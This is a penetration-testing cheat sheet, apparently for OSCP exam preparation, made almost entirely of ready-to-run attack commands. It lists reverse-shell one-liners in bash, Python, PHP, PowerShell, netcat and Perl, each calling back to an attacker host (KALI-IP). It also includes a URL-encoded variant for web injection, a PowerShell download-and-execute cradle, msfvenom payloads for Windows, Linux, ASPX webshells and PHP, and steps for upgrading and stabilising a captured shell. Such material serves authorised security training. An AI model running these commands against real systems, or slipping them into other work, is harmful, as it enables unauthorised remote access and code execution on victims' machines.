# Shell Upgrade & Reverse Shell Generation
# OSCP Ultimate Cheat Sheet

---

## REVERSE SHELL ONE-LINERS

### Bash
bash -c 'bash -i >& /dev/tcp/KALI-IP/4444 0>&1'
# URL encoded for web injection:
bash%20-c%20%27bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2FKALI-IP%2F4444%200%3E%261%27

### Python3
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("KALI-IP",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'

### PHP
php -r '$sock=fsockopen("KALI-IP",4444);exec("/bin/bash -i <&3 >&3 2>&3");'

### PowerShell (Windows)
powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://KALI-IP/shell.ps1')"
# Or directly:
powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('KALI-IP',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length))-ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$sb=$r+'PS '+(pwd).Path+'> ';$x=([text.encoding]::ASCII).GetBytes($sb);$s.Write($x,0,$x.Length)}"

### Netcat
nc -e /bin/bash KALI-IP 4444
# If nc doesn't support -e:
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc KALI-IP 4444 > /tmp/f

### Perl
perl -e 'use Socket;$i="KALI-IP";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/bash -i");'

---

## TTY UPGRADE (always do this right after getting shell)

### The One True Method (memorise this):
# 1. On target:
python3 -c 'import pty; pty.spawn("/bin/bash")'
# 2. Press: Ctrl+Z
# 3. On Kali:
stty raw -echo; fg
# 4. Press Enter twice
# 5. On target:
export TERM=xterm
stty rows 38 cols 116  # match your terminal size

### If python3 not available:
script /dev/null -c bash
# Then same Ctrl+Z → stty raw -echo → fg steps

### Socat (perfect shell, no upgrade needed):
# Kali:
socat file:`tty`,raw,echo=0 TCP-LISTEN:4444
# Target:
socat exec:'bash -li',pty,stderr,setsid,sigint,sane TCP:KALI-IP:4444

---

## MSFVENOM PAYLOADS

### Windows Reverse Shell EXE
msfvenom -p windows/x64/shell_reverse_tcp LHOST=KALI-IP LPORT=4444 -f exe -o shell.exe

### Windows PowerShell
msfvenom -p windows/x64/powershell_reverse_tcp LHOST=KALI-IP LPORT=4444 -f exe -o shell.exe

### Linux ELF
msfvenom -p linux/x64/shell_reverse_tcp LHOST=KALI-IP LPORT=4444 -f elf -o shell.elf
chmod +x shell.elf

### ASPX (IIS webshell)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=KALI-IP LPORT=4444 -f aspx -o shell.aspx

### PHP Reverse Shell
msfvenom -p php/reverse_php LHOST=KALI-IP LPORT=4444 -f raw -o shell.php

---

## LISTENERS
nc -lvnp 4444
rlwrap nc -lvnp 4444    # with arrow keys/history (best for Windows)
